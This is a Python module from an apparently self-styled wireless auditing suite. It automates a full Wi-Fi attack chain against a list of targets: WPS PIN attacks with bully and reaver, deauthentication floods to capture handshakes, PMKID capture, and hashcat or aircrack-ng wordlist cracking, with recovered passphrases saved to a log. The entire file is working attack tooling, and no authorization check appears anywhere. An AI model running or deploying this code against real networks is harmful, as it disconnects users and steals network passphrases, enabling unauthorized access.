"""
core/attack_manager.py — 15-Minute Attack Loop & Advanced Cracking Phase
mg-fi Automated Wireless Security Auditing Suite
"""

import os
import re
import sys
import json
import time
import signal
import select
import datetime
import subprocess
import threading
from pathlib import Path
from typing import List, Optional, Tuple

from rich.live import Live
from ui.display import (
    console, show_phase_header, show_interrupt_menu,
    show_success, show_failure, build_crack_progress,
    divider, print_info, print_ok, print_warn, print_err,
)

# Anchor paths to the directory where main.py lives, not CWD
_SCRIPT_DIR  = Path(__file__).parent.parent.resolve()
CAPTURES_DIR = _SCRIPT_DIR / "captures"
LOGS_DIR     = _SCRIPT_DIR / "logs"
CRACKED_LOG  = LOGS_DIR / "cracked.json"

PHASE_TIMEOUT = 300   # 5 minutes per phase

# ─────────────────────────────────────────────
# LOGGING HELPERS
# ─────────────────────────────────────────────
def _ensure_dirs() -> None:
    CAPTURES_DIR.mkdir(parents=True, exist_ok=True)
    LOGS_DIR.mkdir(parents=True, exist_ok=True)


def _capture_dir(target: dict) -> Path:
    raw_essid = target.get("ESSID", "") or "hidden"  # avoid empty string before sanitise
    essid = re.sub(r"[^\w\-]", "_", raw_essid)
    bssid = target.get("BSSID", "00:00:00:00:00:00").replace(":", "-")
    ts    = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    path  = CAPTURES_DIR / f"{essid}_{bssid}_{ts}"
    path.mkdir(parents=True, exist_ok=True)
    return path


def _log_crack(target: dict, psk: str, method: str) -> None:
    """Append a successful crack to logs/cracked.json."""
    LOGS_DIR.mkdir(parents=True, exist_ok=True)
    entry = {
        "BSSID":     target.get("BSSID"),
        "ESSID":     target.get("ESSID"),
        "PSK":       psk,
        "Method":    method,
        "Timestamp": datetime.datetime.now().isoformat(),
    }
    records = []
    if CRACKED_LOG.exists():
        try:
            records = json.loads(CRACKED_LOG.read_text())
        except json.JSONDecodeError:
            records = []
    records.append(entry)
    CRACKED_LOG.write_text(json.dumps(records, indent=2))
    print_ok(f"Result saved to [cyan]{CRACKED_LOG}[/cyan]")


# ─────────────────────────────────────────────
# SUBPROCESS RUNNER WITH INTERRUPT SUPPORT
# ─────────────────────────────────────────────
class _AttackInterrupt(Exception):
    """Raised when Ctrl+C is caught mid-attack."""


def _run_phase(cmd: List[str], timeout: int) -> Tuple[bool, str]:
    """
    Run a subprocess for up to `timeout` seconds.
    Returns (timed_out/interrupted, stdout+stderr).
    Raises _AttackInterrupt on Ctrl+C.
    """
    proc = subprocess.Popen(
        cmd,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        preexec_fn=os.setsid,
        text=True,
    )
    output_lines: List[str] = []
    interrupted = False

    try:
        stdout, stderr = proc.communicate(timeout=timeout)
        output_lines.append(stdout + stderr)
    except subprocess.TimeoutExpired:
        # Must call communicate() after timeout to drain+close pipes, avoid zombie I/O
        try:
            proc.stdout.close()  # type: ignore[union-attr]
            proc.stderr.close()  # type: ignore[union-attr]
        except Exception:
            pass
        _kill_proc(proc)
        interrupted = True
    except KeyboardInterrupt:
        _kill_proc(proc)
        raise _AttackInterrupt()

    out = "\n".join(output_lines)
    return interrupted, out


def _kill_proc(proc: subprocess.Popen) -> None:
    try:
        os.killpg(os.getpgid(proc.pid), signal.SIGTERM)
        proc.wait(timeout=3)
    except Exception:
        try:
            proc.kill()
        except Exception:
            pass


# ─────────────────────────────────────────────
# PHASE 1 — BULLY (WPS)
# ─────────────────────────────────────────────
def _phase_bully(target: dict, mon_iface: str) -> Optional[str]:
    show_phase_header(target, 1, "Bully (WPS)")
    bssid = target["BSSID"]
    ch    = target.get("CH", "6")
    cmd   = ["bully", mon_iface, "-b", bssid, "-c", ch, "-d", "-v", "3"]

    try:
        timed_out, out = _run_phase(cmd, PHASE_TIMEOUT)
    except _AttackInterrupt:
        raise

    # Detect success
    match = re.search(r"WPS PIN\s*[:=]\s*(\S+).*?PSK\s*[:=]\s*(\S+)", out, re.DOTALL)
    if match:
        return match.group(2)
    # Alternative pattern
    match2 = re.search(r"[Pp][Ss][Kk]\s*[:=]\s*(['\"]?)(.+?)\1$", out, re.MULTILINE)
    if match2:
        return match2.group(2).strip()
    return None


# ─────────────────────────────────────────────
# PHASE 2 — REAVER (WPS)
# ─────────────────────────────────────────────
def _phase_reaver(target: dict, mon_iface: str) -> Optional[str]:
    show_phase_header(target, 2, "Reaver (WPS fallback)")
    bssid = target["BSSID"]
    ch    = target.get("CH", "6")
    cmd   = ["reaver", "-i", mon_iface, "-b", bssid, "-c", ch, "-vv", "-K", "1"]

    try:
        timed_out, out = _run_phase(cmd, PHASE_TIMEOUT)
    except _AttackInterrupt:
        raise

    match = re.search(r"WPA PSK:\s*['\"]?(.+?)['\"]?\s*$", out, re.MULTILINE)
    if match:
        return match.group(1).strip()
    return None


# ─────────────────────────────────────────────
# PHASE 3 — HANDSHAKE CAPTURE
# ─────────────────────────────────────────────
def _phase_handshake(target: dict, mon_iface: str) -> Optional[Path]:
    """
    Deploy aireplay-ng deauth + airodump-ng capture.
    Returns path to captured .cap file or None.
    """
    show_phase_header(target, 3, "Handshake Capture")
    bssid   = target["BSSID"]
    ch      = target.get("CH", "6")
    cap_dir = _capture_dir(target)
    prefix  = str(cap_dir / "handshake")

    dump_cmd = [
        "airodump-ng",
        "--bssid", bssid,
        "--channel", ch,
        "--write", prefix,
        "--output-format", "cap",
        mon_iface,
    ]
    deauth_cmd = [
        "aireplay-ng",
        "--deauth", "10",
        "-a", bssid,
        mon_iface,
    ]

    dump_proc = subprocess.Popen(
        dump_cmd,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        preexec_fn=os.setsid,
    )

    try:
        # Stagger deauths every 30 seconds
        deadline = time.time() + PHASE_TIMEOUT
        while time.time() < deadline:
            subprocess.run(deauth_cmd, capture_output=True, timeout=30)
            # Check if handshake is captured
            cap_file = Path(prefix + "-01.cap")
            if cap_file.exists() and _has_handshake(cap_file, bssid):
                print_ok("Handshake captured!")
                return cap_file
            time.sleep(5)
    except KeyboardInterrupt:
        raise _AttackInterrupt()
    finally:
        _kill_proc(dump_proc)

    # Final check
    cap_file = Path(prefix + "-01.cap")
    if cap_file.exists() and _has_handshake(cap_file, bssid):
        return cap_file

    print_warn("Handshake not captured within timeout.")
    return None


def _has_handshake(cap_file: Path, bssid: str) -> bool:
    """Use aircrack-ng to check if the .cap contains a handshake."""
    result = subprocess.run(
        ["aircrack-ng", str(cap_file)],
        capture_output=True, text=True,
    )
    return "1 handshake" in result.stdout or "handshake" in result.stdout.lower()


# ─────────────────────────────────────────────
# PHASE 4 — PMKID CAPTURE (CLIENTLESS)
# ─────────────────────────────────────────────
def _phase_pmkid(target: dict, mon_iface: str) -> Optional[Path]:
    """Capture PMKID using hcxdumptool."""
    show_phase_header(target, 4, "PMKID Capture (hcxdumptool)")
    ch      = target.get("CH", "6")
    cap_dir = _capture_dir(target)
    out_file = cap_dir / "pmkid.pcapng"

    # Try newer -w syntax first
    cmd = [
        "hcxdumptool", "-i", mon_iface, "-w", str(out_file), "-c", ch, "--enable_status=1"
    ]
    try:
        timed_out, out = _run_phase(cmd, 60)
    except _AttackInterrupt:
        raise

    if not out_file.exists() or out_file.stat().st_size == 0:
        # Fallback to older -o syntax for hcxdumptool v6.2.x
        cmd[3] = "-o"
        try:
            timed_out, out = _run_phase(cmd, 60)
        except _AttackInterrupt:
            raise

    if out_file.exists() and out_file.stat().st_size > 0:
        print_ok("PMKID capture finished.")
        return out_file

    print_warn("PMKID not captured within timeout.")
    return None


# ─────────────────────────────────────────────
# HASHCAT CONVERSION & CRACKING
# ─────────────────────────────────────────────
def _convert_to_hc22000(cap_file: Path) -> Optional[Path]:
    """Convert .cap or .pcapng to .hc22000 format."""
    hc_file = cap_file.with_suffix(".hc22000")
    cmd = ["hcxpcapngtool", "-o", str(hc_file), str(cap_file)]
    subprocess.run(cmd, capture_output=True, text=True)
    
    if hc_file.exists() and hc_file.stat().st_size > 0:
        lines = hc_file.read_text(errors="ignore").splitlines()
        if any(l.startswith("WPA") for l in lines):
            print_ok(f"Converted capture to Hashcat format: {hc_file.name}")
            return hc_file
    print_warn("Failed to extract valid hashes for Hashcat (or no PMKID/handshake inside).")
    return None


def _crack_hashcat(hc_file: Path, target: dict, wordlist: str) -> Optional[str]:
    """Crack .hc22000 file using Hashcat."""
    bssid = target["BSSID"]
    cmd = ["hashcat", "-m", "22000", str(hc_file), wordlist, "--force"]
    
    print_info(f"Starting Hashcat crack for {bssid} ... [5 min timer]")
    
    proc = subprocess.Popen(
        cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True,
        preexec_fn=os.setsid
    )
    
    crack_deadline = time.time() + PHASE_TIMEOUT
    try:
        while True:
            line = proc.stdout.readline()  # type: ignore[union-attr]
            if not line and proc.poll() is not None:
                break
            if "Status" in line and "Cracked" in line:
                break
            if time.time() > crack_deadline:
                print_warn("Hashcat timer expired (5 min).")
                break
    except KeyboardInterrupt:
        pass
    finally:
        _kill_proc(proc)
        
    # Check for cracked password
    show_cmd = ["hashcat", "-m", "22000", str(hc_file), "--show"]
    res = subprocess.run(show_cmd, capture_output=True, text=True)
    for line in res.stdout.splitlines():
        if line.startswith("WPA") or len(line.split(":")) >= 4:
            parts = line.split(":")
            if len(parts) >= 2:
                return parts[-1].strip()
    return None


# ─────────────────────────────────────────────
# WORDLIST PROMPT (30s timer)
# ─────────────────────────────────────────────
def _prompt_wordlist(default: str = "mg_pass.txt", timeout: int = 30) -> str:
    """
    Prompt user for a custom wordlist path with a 30s timer.
    Returns the resolved path string.
    """
    console.print(
        f"\n[bold yellow]Enter custom wordlist path "
        f"(Default: [cyan]{default}[/cyan]) [{timeout}s][/bold yellow]: ",
        end="",
    )
    sys.stdout.flush()

    user_path = ""
    try:
        rlist, _, _ = select.select([sys.stdin], [], [], float(timeout))
        if rlist:
            user_path = sys.stdin.readline().strip()
    except Exception:
        pass

    if not user_path:
        console.print()
        user_path = default

    if not os.path.isfile(user_path):
        print_warn(f"Wordlist '[cyan]{user_path}[/cyan]' not found; "
                   f"falling back to [cyan]{default}[/cyan].")
        user_path = default

    if not os.path.isfile(user_path):
        print_err(f"Default wordlist '{default}' also not found. Skipping crack phase.")
        return ""

    print_ok(f"Using wordlist: [cyan]{user_path}[/cyan]")
    return user_path


# ─────────────────────────────────────────────
# CRACKING PHASE — Live Progress
# ─────────────────────────────────────────────
def _crack_handshake(cap_file: Path, target: dict, wordlist: str) -> Optional[str]:
    """
    Run aircrack-ng with a live Rich progress bar.
    Returns the PSK string if found, else None.
    """
    bssid = target["BSSID"]
    cmd   = ["aircrack-ng", "-w", wordlist, "-b", bssid, str(cap_file)]

    # Count wordlist lines for percentage calc
    total_lines = _count_lines(wordlist)

    progress = build_crack_progress()
    crack_deadline = time.time() + 300   # 5-minute crack timer

    psk_found: Optional[str] = None

    with Live(progress, console=console, refresh_per_second=4):
        task_id = progress.add_task(
            "crack",
            total=total_lines,
            keys_sec="0",
            countdown=_fmt_countdown(300),
        )

        proc = subprocess.Popen(
            cmd,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
        )

        try:
            for line in proc.stdout:  # type: ignore[union-attr]
                # Aircrack-ng status line: "12345 / 100000  keys tested (5432.12 k/s)"
                now = time.time()
                remaining = max(0.0, crack_deadline - now)
                countdown_str = _fmt_countdown(int(remaining))

                keys_match = re.search(r"(\d+)\s*/\s*\d+\s*keys tested\s*\(([0-9.]+)\s*k", line)
                if keys_match:
                    tested   = int(keys_match.group(1))
                    keys_sec = keys_match.group(2)
                    progress.update(task_id,
                                    completed=tested,
                                    keys_sec=keys_sec,
                                    countdown=countdown_str)

                # Check for KEY FOUND
                found_match = re.search(r"KEY FOUND!\s*\[\s*(.+?)\s*\]", line)
                if found_match:
                    psk_found = found_match.group(1)
                    progress.update(task_id, completed=total_lines,
                                    countdown="DONE")
                    break

                if remaining <= 0:
                    print_warn("Crack timer expired (5 min).")
                    break

        except KeyboardInterrupt:
            pass
        finally:
            _kill_proc(proc)

    return psk_found


def _count_lines(filepath: str) -> int:
    """Fast line count for wordlist."""
    count = 0
    try:
        with open(filepath, "rb") as f:
            for _ in f:
                count += 1
    except OSError:
        count = 1
    return count or 1


def _fmt_countdown(seconds: int) -> str:
    m, s = divmod(seconds, 60)
    return f"{m:02d}:{s:02d}"


# ─────────────────────────────────────────────
# MAIN ATTACK LOOP
# ─────────────────────────────────────────────
def run_attack_loop(targets: List[dict], mon_iface: str) -> None:
    """
    For each target: run Bully → Reaver → Handshake → Crack.
    Handles Ctrl+C with an interrupt menu.
    """
    _ensure_dirs()
    wordlist = _prompt_wordlist()

    for t_idx, target in enumerate(targets, start=1):
        essid = target.get("ESSID") or "Hidden"
        bssid = target.get("BSSID", "N/A")
        divider(f"Target {t_idx}/{len(targets)} : {essid}  ({bssid})")

        psk: Optional[str] = None
        method: Optional[str] = None

        # ── Phase 1: Bully ──────────────────────
        try:
            psk = _phase_bully(target, mon_iface)
            if psk:
                method = "Bully (WPS)"
        except _AttackInterrupt:
            choice = show_interrupt_menu()
            if choice == "s":
                continue
            elif choice == "e":
                return
            # 'c' → fall through to next phase

        # ── Phase 2: Reaver ─────────────────────
        if not psk:
            try:
                psk = _phase_reaver(target, mon_iface)
                if psk:
                    method = "Reaver (WPS)"
            except _AttackInterrupt:
                choice = show_interrupt_menu()
                if choice == "s":
                    continue
                elif choice == "e":
                    return

        # ── Phase 3: Handshake Capture ──────────
        cap_file: Optional[Path] = None
        if not psk:
            try:
                cap_file = _phase_handshake(target, mon_iface)
            except _AttackInterrupt:
                choice = show_interrupt_menu()
                if choice == "s":
                    continue
                elif choice == "e":
                    return

        # ── Phase 4: PMKID Capture ──────────────
        if not psk and not cap_file:
            try:
                cap_file = _phase_pmkid(target, mon_iface)
            except _AttackInterrupt:
                choice = show_interrupt_menu()
                if choice == "s":
                    continue
                elif choice == "e":
                    return

        # ── Crack captured handshake / PMKID ────
        if cap_file and wordlist and not psk:
            hc_file = _convert_to_hc22000(cap_file)
            if hc_file:
                psk = _crack_hashcat(hc_file, target, wordlist)
                if psk:
                    method = "Hashcat (GPU)"

            # Fallback to Aircrack-ng if hashcat fails or conversion avoids
            if not psk:
                psk = _crack_handshake(cap_file, target, wordlist)
                if psk:
                    method = "Aircrack-ng (CPU)"

        # ── Result ──────────────────────────────
        if psk and method:
            show_success(essid, bssid, psk, method)
            _log_crack(target, psk, method)
        else:
            show_failure(essid, bssid)

    divider("Attack Loop Complete")
    print_ok(f"All {len(targets)} target(s) processed.")
